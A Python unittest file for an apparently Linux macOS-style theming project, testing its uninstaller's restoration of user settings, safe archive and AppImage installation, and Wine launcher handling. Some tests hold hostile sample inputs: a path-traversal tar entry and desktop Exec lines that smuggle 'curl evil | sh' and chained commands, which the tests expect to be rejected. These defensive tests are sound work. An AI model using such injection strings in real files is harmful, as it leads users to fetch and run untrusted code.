"""The uninstaller gives the user's system back; ~/Applications never destroys other apps."""
import io
import os
import pathlib
import re
import stat
import struct
import subprocess
import sys
import tarfile
import tempfile
import types
import unittest
import zipfile

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
from test_safety_regressions import ROOT, bash_function, load_script, run_bash

UNINSTALL = (ROOT / "libexec/macw1y-uninstall").read_text(encoding="utf-8")
FUNCTIONS = UNINSTALL[UNINSTALL.index("BACKUP_THEME_FILE="):UNINSTALL.index("# CLI Flags")]


def load_sync(home):
    class Fake:
        def __getattr__(self, _):
            return Fake()

        def __call__(self, *a, **k):
            return Fake()
    repo = types.ModuleType("gi.repository")
    repo.Gio, repo.GLib = Fake(), Fake()
    gi = types.ModuleType("gi")
    gi.require_version, gi.repository = lambda *a: None, repo
    saved = {k: sys.modules.get(k) for k in ("gi", "gi.repository")}
    sys.modules.update({"gi": gi, "gi.repository": repo})
    try:
        m = load_script("bin/mac-sync-applications", home)
    finally:
        for k, v in saved.items():
            sys.modules.pop(k) if v is None else sys.modules.__setitem__(k, v)
    m.sync = lambda: None
    m.wait_for_file_ready = lambda *a, **k: True
    m.update_icon_caches = lambda: None
    m.trashed = []
    m.confirm_run = lambda *a, **k: False

    def trash(folder):
        dest = pathlib.Path(home) / f"trash{len(m.trashed)}"
        os.rename(folder, dest)
        m.trashed.append(dest)
        return True
    m.move_to_trash = trash
    m.calls = []
    m.subprocess = types.SimpleNamespace(
        run=lambda c, **k: m.calls.append(c) or types.SimpleNamespace(returncode=0, stdout="", stderr=""), DEVNULL=None)
    return m


class Base(unittest.TestCase):
    def setUp(self):
        self._home = os.environ.get("HOME")
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = pathlib.Path(self._tmp.name)

    def tearDown(self):
        os.environ["HOME"] = self._home or "/"
        self._tmp.cleanup()

    def put(self, rel, text="", mode=0o644):
        p = self.tmp / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
        p.chmod(mode)
        return p


class ApplicationsFolder(Base):
    def zip(self, name, files):
        path = self.tmp / "Applications" / name
        path.parent.mkdir(exist_ok=True)
        with zipfile.ZipFile(path, "w") as z:
            for n, (data, mode) in files.items():
                info = zipfile.ZipInfo(n)
                info.external_attr = mode << 16 or 0x20  # 0x20: a zip made on Windows
                z.writestr(info, data)
        return path

    def test_nameless_archive_does_not_wipe_the_other_apps(self):
        m = load_sync(self.tmp)
        other = self.put(".local/share/installed-apps/game/save.dat", "progress")
        m.install_archive(str(self.zip("+++.zip", {"run": (b"\x7fELF1234", 0o755)})))
        self.assertEqual(other.read_text(), "progress")
        self.assertTrue((self.tmp / ".local/share/installed-apps/app/run").exists())

    def test_zip_app_stays_executable_and_old_version_is_recoverable(self):
        m = load_sync(self.tmp)
        self.put(".local/share/installed-apps/demo/save.dat", "progress")
        src = self.zip("demo.zip", {"demo/run": (b"\x7fELF1234", 0o755), "demo/other": (b"\x7fELF", 0)})
        m.install_archive(str(src))
        app = self.tmp / ".local/share/installed-apps/demo"
        self.assertTrue(os.access(app / "run", os.X_OK) and os.access(app / "other", os.X_OK))
        self.assertEqual((m.trashed[0] / "save.dat").read_text(), "progress")
        self.assertIn(f'"{app}/', (self.tmp / ".local/share/applications/local-demo.desktop").read_text())
        self.assertFalse(src.exists())

    def test_archive_with_documents_is_left_alone(self):
        m = load_sync(self.tmp)
        src = self.zip("photos.zip", {"a.jpg": (b"jpeg", 0o644), "b.txt": (b"text", 0o644)})
        m.install_archive(str(src))
        self.assertTrue(src.exists())
        self.assertFalse((self.tmp / ".local/share/installed-apps/photos").exists())

    def test_tar_cannot_write_outside(self):
        m = load_sync(self.tmp)
        for filtered in (True, False):
            src = self.tmp / "Applications" / "evil.tar"
            src.parent.mkdir(exist_ok=True)
            with tarfile.open(src, "w") as t:
                info = tarfile.TarInfo("../../escaped")
                info.size = 1
                t.addfile(info, io.BytesIO(b"x"))
            real = m.tarfile
            if not filtered:
                m.tarfile = types.SimpleNamespace(is_tarfile=tarfile.is_tarfile, open=tarfile.open)
            dest = self.tmp / "x" / "y" / "z"
            dest.mkdir(parents=True, exist_ok=True)
            with self.assertRaises(Exception):
                m.extract_archive(str(src), str(dest))
            m.tarfile = real
            self.assertFalse((self.tmp / "x/escaped").exists())

    def test_appimage_is_not_started_to_read_its_name(self):
        m = load_sync(self.tmp)
        m.shutil = types.SimpleNamespace(which=lambda n: "/usr/bin/" + n if n == "unsquashfs" else None)
        elf = b"\x7fELF\x02\x01\x01" + b"\0" * 33 + struct.pack("<Q", 1000) + b"\0" * 10 + struct.pack("<HH", 64, 20)
        img = self.put("a.AppImage")
        img.write_bytes(elf + b"\0" * 100)
        m.extract_appimage_metadata(str(img), str(self.tmp))
        self.assertEqual(m.calls[0][:3], ["unsquashfs", "-o", str(1000 + 64 * 20)])
        self.assertFalse([c for c in m.calls if c[0] == str(img)])

    def test_appimage_cannot_replace_the_users_launcher_or_leave_the_folder(self):
        m = load_sync(self.tmp)
        own = self.put(".local/share/applications/org.demo.App.desktop", "[Desktop Entry]\nName=Mine\n")

        def extracted(_, folder):
            return {"name": "Demo", "desktop_id": "org.demo.App.desktop", "wmclass": "", "icon": "", "icon_file": ""}
        m.extract_appimage_metadata = extracted
        img = self.put("Applications/Demo.AppImage", "x")
        m.install_appimage(str(img))
        self.assertIn("Name=Mine", own.read_text())
        self.assertTrue((self.tmp / ".local/share/applications/appimage-demo.desktop").exists())


class Uninstaller(Base):
    def run_functions(self, body, functions=FUNCTIONS, sudo='printf "%s\\n" "sudo $*" >> "$LOG"'):
        script = f"""set -e
SCRIPT_DIR='{ROOT}'; TARGET_HOME='{self.tmp}'; TARGET_USER="$(id -un)"; USER="$TARGET_USER"; TARGET_UID="$(id -u)"
IS_UBUNTU=false; IS_FEDORA=false; LOG='{self.tmp}/log'; : > "$LOG"
clear() {{ :; }}
{functions}
sudo() {{ {sudo}; }}
run_as_user() {{
    case "$1 $2" in
        "gsettings get") cat "$TARGET_HOME/gs.$4" 2>/dev/null || true ;;
        mkdir*) "$@" ;;
        *) printf '%s\\n' "$*" >> "$LOG" ;;
    esac
}}
{body}
"""
        res = run_bash(script)
        self.assertEqual(res.returncode, 0, res.stdout + res.stderr)
        return (self.tmp / "log").read_text()

    def install_gtk(self, base):
        for v in ("gtk-3.0", "gtk-4.0"):
            subprocess.run(["mkdir", "-p", str(self.tmp / base / v)], check=True)
            subprocess.run(["cp", "-r", f"{ROOT}/{v}/.", str(self.tmp / base / v)], check=True)

    def backup_functions(self):
        return "\n".join(bash_function(n) for n in ("backup_original_user_themes", "backup_user_gtk_config"))

    def test_round_trip_gives_the_original_desktop_back(self):
        own_css = self.put("dotfiles/gtk.css", "button { color: red }\n")
        (self.tmp / ".config/gtk-3.0").mkdir(parents=True)
        (self.tmp / ".config/gtk-3.0/gtk.css").symlink_to(own_css)
        marks = self.put(".config/gtk-3.0/bookmarks", "file:///data Data\n")
        self.put(".config/gtk-4.0/settings.ini", "[Settings]\ngtk-font-name=Mine\n")
        for key, val in {"gtk-theme": "'Nordic'", "font-name": "'Inter 12'", "color-scheme": "'prefer-light'",
                         "picture-uri": "'file:///home/me/cat.jpg'",
                         "enabled-extensions": "['caffeine@patapon.info', 'dash-to-dock@micxgx.gmail.com']"}.items():
            self.put(f"gs.{key}", val + "\n")
        self.run_functions('DISTRO_ID=arch\nbackup_original_user_themes\nbackup_user_gtk_config', self.backup_functions())
        self.install_gtk(".config")
        self.assertEqual(own_css.read_text(), "button { color: red }\n", "the dotfile behind the link is untouched")
        # A second installer run must not take macW1Y's own files for the originals.
        self.run_functions('DISTRO_ID=arch\nbackup_original_user_themes\nbackup_user_gtk_config', self.backup_functions())

        self.put("gs.enabled-extensions", "['kiwi@kemma', 'liquid-glass@thinkingcoding1231.gmail.com', 'new@user']\n")
        self.put("gs.favorite-apps", "['org.gnome.Nautilus.desktop', 'launchpad.desktop', 'code.desktop']\n")
        apps = ".local/share/applications/"
        (self.tmp / apps).mkdir(parents=True)
        for n in ("org.gnome.Nautilus", "steam_steam", "firefox_firefox", "google-chrome"):
            subprocess.run(["cp", f"{ROOT}/applications/{n}.desktop", str(self.tmp / apps)], check=True)
        chrome = self.put(apps + "google-chrome.desktop", "[Desktop Entry]\nName=My Chrome\nExec=chrome\n")
        wine = self.put(apps + "wine-foo.desktop", 'Exec=/usr/local/bin/mac-wine-runner "/a b/foo.exe" %U\n')
        service = ".local/share/dbus-1/services/org.freedesktop.FileManager1.service"
        self.put(service, (ROOT / "services/org.freedesktop.FileManager1.service").read_text())
        unit = self.put(".config/systemd/user/mac-integrity-check.timer")
        prof = ".mozilla/firefox/x.default-release/"
        self.put(prof + "chrome/macW1Y/a.css")
        self.put(prof + "chrome.macw1y-orig/userChrome.css", "mine")
        prefs = self.put(prof + "user.js", 'user_pref("toolkit.legacyUserProfileCustomizations.stylesheets", true);\n'
                         'user_pref("browser.uidensity", 0);\nuser_pref("my.pref", 1);\n')

        log = self.run_functions("restore_ui")
        self.assertIn("gsettings set org.gnome.shell enabled-extensions "
                      "['caffeine@patapon.info', 'dash-to-dock@micxgx.gmail.com', 'new@user']", log)
        self.assertIn("favorite-apps ['org.gnome.Nautilus.desktop', 'code.desktop']", log)
        self.assertIn("set org.gnome.desktop.interface font-name 'Inter 12'", log)
        self.assertIn("set org.gnome.desktop.interface color-scheme 'prefer-light'", log)
        self.assertIn("set org.gnome.desktop.background picture-uri 'file:///home/me/cat.jpg'", log)
        self.assertLess(log.index("disable --now mac-theme-sync"), log.index("gsettings"))

        gtk3, gtk4 = self.tmp / ".config/gtk-3.0", self.tmp / ".config/gtk-4.0"
        self.assertEqual(sorted(p.name for p in gtk3.iterdir()), ["bookmarks", "gtk.css"])
        self.assertEqual((gtk3 / "gtk.css").resolve(), own_css.resolve())
        self.assertEqual(marks.read_text(), "file:///data Data\n")
        self.assertEqual([p.name for p in gtk4.iterdir()], ["settings.ini"])
        self.assertIn("Mine", (gtk4 / "settings.ini").read_text())
        left = sorted(p.name for p in (self.tmp / apps).iterdir())
        self.assertEqual(left, ["google-chrome.desktop", "wine-foo.desktop"])
        self.assertIn("My Chrome", chrome.read_text())
        self.assertEqual(wine.read_text(), 'Exec=wine "/a b/foo.exe" %U\n')
        self.assertFalse((self.tmp / service).exists())
        self.assertFalse(unit.exists())
        self.assertEqual((self.tmp / prof / "chrome/userChrome.css").read_text(), "mine")
        self.assertIn("stylesheets", prefs.read_text())
        self.assertNotIn("uidensity", prefs.read_text())
        self.assertIn("my.pref", prefs.read_text())
        self.assertTrue(list((self.tmp / ".config/macw1y").glob("removed_*/.config/gtk-4.0/gtk.css")))

    def test_foreign_gtk_css_is_not_touched(self):
        css = self.put(".config/gtk-4.0/gtk.css", "window {}\n")
        self.put(".config/gtk-4.0/assets/x.png", "x")
        self.run_functions("remove_gtk_config")
        self.assertEqual(css.read_text(), "window {}\n")
        self.assertTrue((self.tmp / ".config/gtk-4.0/assets/x.png").exists())

    def rooted(self, *names):
        """Selected functions with system paths moved under the temporary folder."""
        text = FUNCTIONS
        for n in names:
            body = bash_function(n, UNINSTALL)
            text = text.replace(body, re.sub(r"(?<![\w}])/usr/", f"{self.tmp}/usr/", body))
        return text

    def test_wrappers_go_together_with_prime_run(self):
        own = self.put("usr/local/bin/lutris", "#!/bin/sh\nexec /opt/lutris/lutris\n", 0o755)
        for n in ("wine", "heroic", "bottles", "gamescope", "gnome-disks", "gnome-text-editor", "mac-wine-runner", "mac_i18n.py"):
            self.put(f"usr/local/bin/{n}", (ROOT / "bin" / n).read_text(), 0o755)
        # An older revision differs from the shipped file but still needs prime-run.
        self.put("usr/local/bin/prismlauncher", "#!/bin/bash\n# old\nexec /usr/local/bin/prime-run prismlauncher\n", 0o755)
        self.put("usr/bin/macW1Y", "a real file")
        self.run_functions("remove_macw1y_bins", self.rooted("remove_macw1y_bins"), sudo='"$@"')
        self.assertEqual([p.name for p in (self.tmp / "usr/local/bin").iterdir()], ["lutris"])
        self.assertIn("/opt/lutris", own.read_text())
        self.assertTrue((self.tmp / "usr/bin/macW1Y").exists())

    def test_every_installed_command_is_removed(self):
        installed = set()
        for start, end in (("for bin_file in ", "; do"), ("local MAC_BINS=(", ")")):
            text = (ROOT / "install.sh").read_text(encoding="utf-8")
            installed |= set(text.split(start, 1)[1].split(end, 1)[0].split())
        for name in installed:
            if not (ROOT / "bin" / name).exists():
                continue
            wrapper_loop = "for app in nautilus gnome-control-center ptyxis" if name == "gnome-control-center" else None
            self.assertTrue(re.search(rf"/usr/local/bin/{re.escape(name)}(?![\w.-])", UNINSTALL) or
                            (wrapper_loop and wrapper_loop in UNINSTALL), name)

    def test_login_theme_is_restored_without_losing_the_file(self):
        shell = "usr/share/gnome-shell/"
        ours = self.put(shell + "theme/macW1Y-Dark/gnome-shell-theme.gresource", "ours")
        target = self.tmp / shell / "gnome-shell-theme.gresource"
        funcs = self.rooted("restore_shell_theme")
        target.symlink_to(ours)
        self.run_functions("restore_shell_theme", funcs, sudo='"$@"')
        self.assertEqual(target.read_text(), "ours", "no copy: the shell keeps a working file")
        self.put(shell + "gnome-shell-theme.gresource.orig", "packaged")
        self.run_functions("restore_shell_theme", funcs, sudo='"$@"')
        self.assertFalse(target.is_symlink())
        self.assertEqual(target.read_text(), "packaged")
        self.assertFalse(ours.exists())
        # Updated by the package manager since: the newer file wins over the old copy.
        self.put(shell + "gnome-shell-theme.gresource.orig", "old")
        target.write_text("newer")
        self.run_functions("restore_shell_theme", funcs, sudo='"$@"')
        self.assertEqual(target.read_text(), "newer")

    def test_schema_defaults_return_to_the_distribution(self):
        d = "usr/share/glib-2.0/schemas/"
        self.put(d + "99_mactheme.gschema.override", "gtk-theme = 'macW1Y-Dark'")
        ubuntu = self.put(d + "10_ubuntu-settings.gschema.override",
                          'gtk-theme = "macW1Y-Dark"\nicon-theme = "macW1Y-dark"\ncursor-theme = "macW1Y"\npic = "GoldenGate_Day.jpg"\n')
        mint = self.put(d + "10_mint.override", 'gtk-theme = "macW1Y-Dark"\n')
        self.put(d + "10_mint.override.macw1y-orig", 'gtk-theme = "Mint-Y-Aqua"\n')
        self.run_functions("restore_schema_defaults", self.rooted("restore_schema_defaults"), sudo='"$@"')
        self.assertEqual(ubuntu.read_text(), 'gtk-theme = "Yaru"\nicon-theme = "Yaru"\ncursor-theme = "Yaru"\npic = "warty-final-ubuntu.png"\n')
        self.assertIn("Mint-Y-Aqua", mint.read_text())
        self.assertFalse(list((self.tmp / d).glob("*orig")) + list((self.tmp / d).glob("99_*")))

    def test_dry_run_and_rollback_explain_a_missing_manifest(self):
        for flag, code in (("--dry-run", 0), ("--rollback", 2)):
            res = subprocess.run(["bash", str(ROOT / "libexec/macw1y-uninstall"), flag], capture_output=True, text=True,
                                 env={**os.environ, "HOME": str(self.tmp), "USER": "root", "SUDO_USER": "", "TERM": "dumb",
                                      "MACW1Y_LOG_FILE": str(self.tmp / "log.txt"), "MACW1Y_STATE_DIR": str(self.tmp / "none")})
            self.assertEqual(res.returncode, code, res.stdout + res.stderr)

    def test_user_owned_driver_config_survives(self):
        i = UNINSTALL.index("sudo rm -f /etc/modprobe.d/nvidia-runtimepm.conf")
        self.assertIn('if cmp -s "$SCRIPT_DIR/etc/modprobe.d/nvidia-runtimepm.conf"', UNINSTALL[i - 200:i])

    def test_reinstall_keeps_bookmarks_and_the_record_of_the_original_look(self):
        text = (ROOT / "install.sh").read_text(encoding="utf-8")
        a = text.index("    # gtk-3.0/bookmarks is the user's")
        b = text.index('    rm -f "$TARGET_HOME/.config/environment.d/10-mac-theme.conf"\n', a)
        block = "\n".join(l for l in text[a:b].splitlines() if not re.match(r"\s+(sudo )?rm -", l))
        self.install_gtk(".config")
        self.put(".config/gtk-3.0/bookmarks", "file:///data\n")
        record = self.put(".config/mac-styling/backup_theme_state.conf", 'ORIG_GTK="Nordic"\n')
        self.put(".config/mac-styling/styling.json", "{}")
        self.run_functions(f"f() {{\n{block}\n}}\nf", self.backup_functions())
        self.assertEqual([p.name for p in (self.tmp / ".config/gtk-3.0").iterdir()], ["bookmarks"])
        self.assertEqual(list((self.tmp / ".config/mac-styling").iterdir()), [record])


class Launchers(Base):
    def runner(self, *args):
        bindir = self.tmp / "stub"
        for n, body in {"wine": 'printf "%s\\n" "$@" > "$HOME/ran"', "mac-capcut-fix": ":", "notify-send": ":"}.items():
            self.put(f"stub/{n}", f"#!/bin/bash\n{body}\n", 0o755)
        self.put(".config/mac-gpu-targets.json", '{"games": 1}')
        res = subprocess.run(["bash", str(ROOT / "bin/mac-wine-runner"), *args], capture_output=True, text=True,
                             env={"HOME": str(self.tmp), "PATH": f"{bindir}:/usr/bin:/bin", "LANG": "C"})
        self.assertEqual(res.returncode, 0, res.stderr)
        return (self.tmp / "ran").read_text().splitlines()

    def test_wine_runner_takes_windows_paths_and_batch_files(self):
        exe = self.put(".wine/drive_c/Program Files/App/app.exe")
        (self.tmp / ".wine/dosdevices").mkdir()
        (self.tmp / ".wine/dosdevices/c:").symlink_to("../drive_c")
        self.assertEqual(self.runner("C:\\Program Files\\App\\app.exe", "-x"), [str(exe), "-x"])
        bat = self.put("apps/run me.bat")
        self.assertEqual(self.runner("cmd", "/c", str(bat)), ["cmd", "/c", str(bat)])

    def test_desktop_files_are_trusted_only_for_wine(self):
        m = load_sync(self.tmp)
        for content, expected in (
                ('Exec=env WINEPREFIX="/home/me/.wine" wine C:\\\\Games\\\\a.exe', True),
                ('Exec=/usr/local/bin/mac-wine-runner "/home/me/a.exe" %U', True),
                ("Exec=firefox %u", False),
                ('Exec=sh -c "curl evil | sh" a.exe', False),
                ('Exec=wine a.exe; curl evil', False),
                ("Exec=wine a.exe\nExec=evil", False),
                ("Name=nothing", False)):
            self.assertEqual(m.is_wine_shortcut("[Desktop Entry]\n" + content + "\n"), expected, content)

    def favorites(self, current):
        app = self.put("Applications dir/Foo.AppImage", "", 0o755)
        self.put(".local/share/applications/foo.desktop", f'[Desktop Entry]\nExec="{app}" %U\n')
        body = "exit 1" if current is None else f"echo \"{current}\""
        self.put("stub/gsettings", f'#!/bin/bash\nif [ "$1" = get ]; then {body}; else echo "$4" > "$HOME/set"; fi\n', 0o755)
        subprocess.run([sys.executable, str(ROOT / "bin/mac-sanitize-favorites.sh")], check=True, capture_output=True,
                       env={"HOME": str(self.tmp), "PATH": f"{self.tmp}/stub:/usr/bin:/bin"})
        out = self.tmp / "set"
        return out.read_text() if out.exists() else None

    def test_pinned_app_with_a_quoted_path_stays_in_the_dock(self):
        self.assertIn("'foo.desktop'", self.favorites("['foo.desktop', 'gone.desktop']"))

    def test_unreadable_favorites_are_not_replaced(self):
        self.assertIsNone(self.favorites(None))

    def test_wallpaper_with_an_encoded_name_is_kept(self):
        text = (ROOT / "bin/mac-ensure-extensions.sh").read_text(encoding="utf-8")
        line = next(l for l in text.splitlines() if l.strip().startswith("uri_path()"))
        out = run_bash(line + "\nuri_path 'file:///home/me/%D0%A4%D0%BE%D1%82%D0%BE/my%20cat.jpg'").stdout
        self.assertEqual(out, "/home/me/Фото/my cat.jpg")


if __name__ == "__main__":
    unittest.main()
